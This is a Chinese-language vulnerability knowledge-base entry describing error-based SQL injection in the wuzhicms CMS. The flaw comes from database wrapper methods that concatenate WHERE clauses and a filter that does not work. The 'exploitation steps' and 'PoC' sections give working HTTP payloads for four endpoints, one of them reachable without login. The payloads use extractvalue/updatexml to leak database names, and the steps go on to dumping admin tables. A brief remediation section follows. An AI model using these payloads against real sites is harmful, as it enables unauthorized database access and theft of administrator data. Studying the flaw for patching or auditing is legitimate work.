---
id: web-generic-sqli-wuzhicms-get-list-where-concat-multi-entry
title: wuzhicms db 封装 get_list/get_one/delete 直接拼接 where 且 query 报错回显：后台会员组/广告/来源管理与前台短信校验四处报错注入
type: scenario
domain: web
path: web/generic/sqli
technique: wuzhicms-db-where-concat-error-sqli
aliases:
- wuzhicms SQL 注入
- wuzhicms 报错注入
- WUZHI_mysqli get_list 注入
- member group del groupid 注入
- sms_check param 注入
- array2sql 过滤绕过
tags:
- php
- wuzhicms
- sqli
- error-based
- cms
- source-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V786
  verified_at: '2026-11-14T22:50:01+08:00'
  notes: 已对照原文61图与v4.1.0源码核对；修正：array2sql数组分支第五个过滤字符为单引号、DB封装实为WUZHI_mysqli（mysqli.class.php）、promote入口实为search()（路由m=promote&f=index&v=search，原文未展示完整路由）、copyfrom路径为coreframe/app/core/admin/copyfrom.php；前台sms_check注入原文实测外带库名www_wuzhicms_com，后台三处原文示例仅到报错回显，等价updatexml PoC未实网复现
---

## 一句话结论

wuzhicms 的数据库封装层 `WUZHI_mysqli::get_list/get_one/delete`（原文环境 db type=mysqli）把调用方传入的 `where` 字符串原样拼接进 SQL，`query()` 出错时又会把完整 SQL 和 MySQL 错误输出到页面；`WUZHI_db` 的 `array2sql()` 对字符串只做 `str_replace('%20')/str_replace('%27')` 字面量替换（PHP 已解码输入后无效），因此后台会员组删除（`groupid`，DELETE 语句）、后台广告管理（`keywords`）、后台来源管理（`keywords`）、前台 `/api/sms_check.php`（`param`）四处均可直接报错注入，前台那处无需任何认证即可 `extractvalue` 外带数据库名。

## 原理

- **统一危险 sink**：`coreframe/app/core/libs/class/mysqli.class.php`（原文截图即此类，使用 `mysqli_query`/`mysqli_real_escape_string`；库内另有 mysql.class.php 同构实现）中
  `get_one()/get_list()` 拼成 `SELECT <field> FROM `表` <where><group><order><limit>`；
  `delete()` 拼成 `DELETE FROM `表` <where>`；
  `db.class.php` 的包装方法只把 `$where` 交给 `array2sql()` 后直接下传，不做参数化。
- **array2sql 的假过滤**：数组分支替换 `%20`、`%27`、`(`、`)`、`'`（单引号）五个字符串；字符串分支只替换 `%20` 与 `%27`。由于 PHP 已对 GET/POST 做一次 URL 解码，攻击者输入里的单引号、空格是字面字符，不含 `%27`/`%20` 文本，替换不生效；反而「二次编码」（`%2527` 解码为 `%27`）会被替换删掉——过滤逻辑正好挡反了方向。
- **报错回显**：`query()` 中 `mysqli_query` 失败且 `$type != 'SILENT'` 时调用 `halt('MySQL Query Error', $sql)`，页面直接输出 SQL 语句与 MySQL 报错文本，天然是 error-based 注入的出口。
- **四处可控入口**：调用方都把用户输入拼进 `where`：
  1. `coreframe/app/member/admin/group.php` `del()`：非数组时 `$where = ' = '.$GLOBALS['groupid']`，拼进 `delete('member_group', 'issystem != 1 AND groupid'.$where)`；
  2. `coreframe/app/promote/admin/index.php` `search()`：`fieldtype=='place'` 时 `$where = "`siteid`='$siteid' AND `name` LIKE '%$keywords%'"`（表 `promote_place`），否则 `$where = "`siteid`='$siteid' AND `$fieldtype` LIKE '%$keywords%'"`（表 `promote`，`$fieldtype` 也直接拼进列名）；`siteid` 还来自可篡改的 cookie；
  3. `coreframe/app/core/admin/copyfrom.php` `listing()`：`$where = "`name` LIKE '%$keywords%'"`；
  4. `www/api/sms_check.php`：`$code = strip_tags($GLOBALS['param'])` 后拼 `"`code`='$code' AND `posttime`>$posttime"` 进 `get_one('sms_checkcode', ...)`。
- **路由规律**：`index.php?m=<模块>&f=<控制器>&v=<方法>&_su=wuzhicms`；带 `_su=wuzhicms` 时 `load_file()` 会到模块的 `admin` 子目录加载控制器，即进入后台功能。

## 触发条件

- 前台 `/api/sms_check.php`：无认证，直接公网可打。
- 三处后台入口：需要有效的后台管理员会话（`_su=wuzhicms` 后台路由）。
- MySQL 版本需支持 `updatexml`/`extractvalue`（5.1+ 常用函数；高版本 MySQL 8 仍可用其他报错函数替代）。
- 数据库错误未被全局 `display_errors=off` 吞掉（wuzhicms 的 `halt()` 主动输出，与会话无关）。

## 利用步骤

1. 前台确认注入：请求 `/api/sms_check.php?param=1%27+or%20extractvalue(1,concat(0x7e,(select%20database())))%23`，页面回显 `XPATH syntax error: '~<数据库名>...'`。
2. 后台会员组删除注入：带管理员 Cookie 请求 `m=member&f=group&v=del&groupid=1%20and%20updatexml(1,concat(0x7e,database(),0x7e),1)&_su=wuzhicms`，页面报错回显拼接后的 `DELETE FROM `wz_member_group` WHERE issystem != 1 AND groupid = 1 and updatexml(...)`。
3. 后台广告管理注入：控制器为 `coreframe/app/promote/admin/index.php`（类名 `index`，路由 `m=promote&f=index&v=search`；原文未展示该请求的完整路由，按框架 m=模块/f=控制器/v=方法 规律构造）。请求 `m=promote&f=index&v=search&fieldtype=place&keywords=1%25%27%20or%20extractvalue(1,concat(0x7e,database()))%23&_su=wuzhicms`（`%25` 为 LIKE 通配符 `%`），报错页回显 `SELECT COUNT(*) ... FROM `wz_promote_place` WHERE `siteid`='1' AND `name` LIKE '%1' ...`。
4. 后台来源管理注入：请求 `m=core&f=copyfrom&v=listing&keywords=%27&_su=wuzhicms` 先确认报错（`LIKE '%'` 语法错误），再用 `keywords=%27%20or%20updatexml(1,concat(0x7e,database()),1)%23` 外带数据。
5. 从报错信息逐步 `database()`、`user()`、`version()`，再按库表结构拖 `wz_admin` 等敏感表。

## PoC

```text
# 前台（无认证），已验证可外带数据库名
GET /api/sms_check.php?param=1%27+or%20extractvalue(1,concat(0x7e,(select%20database())))%23 HTTP/1.1
Host: target

# 后台会员组删除（DELETE 语句注入；原文示例为语法错误回显，这里用可执行 updatexml 的等价形式）
GET /index.php?m=member&f=group&v=del&groupid=1%20and%20updatexml(1,concat(0x7e,database(),0x7e),1)&_su=wuzhicms HTTP/1.1
Cookie: <管理员会话>

# 后台来源管理
GET /index.php?m=core&f=copyfrom&v=listing&keywords=%27%20or%20updatexml(1,concat(0x7e,database()),1)%23&_su=wuzhicms HTTP/1.1
Cookie: <管理员会话>
```

## 变体与关联

- 变体：`promote` 的 `siteid` 取自 `get_cookie('siteid')`，同为未转义拼接，可把注入点移到 Cookie；`fieldtype` 未过滤直接拼进列名（`AND `$fieldtype` LIKE ...`），也可作为注入点。
- 变体：会员组 `groupid` 传数组时走 `' IN ('.implode(',', ...).')'` 分支，同样未过滤。
- 关联：[[web-generic-sqli-error-based-extraction]]（报错注入通法）；`array2sql` 只换固定字符串的模式与常见「只过滤一次/过滤方向错误」黑名单缺陷同类。
- 边界：四处需分别验证；后台三处依赖管理员会话，前台 `sms_check` 才构成未授权入口。`strip_tags` 不影响引号与 SQL 关键字。

## 检测与防御

- 所有 `get_one/get_list/delete/update` 的 `where` 改为参数化或字段白名单拼装，禁止字符串直拼。
- 移除 `halt()` 中的 SQL 原文输出，线上关闭 `display_errors`，异常只记日志。
- 升级/修复 wuzhicms（作者已停止维护，建议替换或自行打补丁）；WAF 对 `updatexml|extractvalue|XPath` 关键字可作辅助拦截。
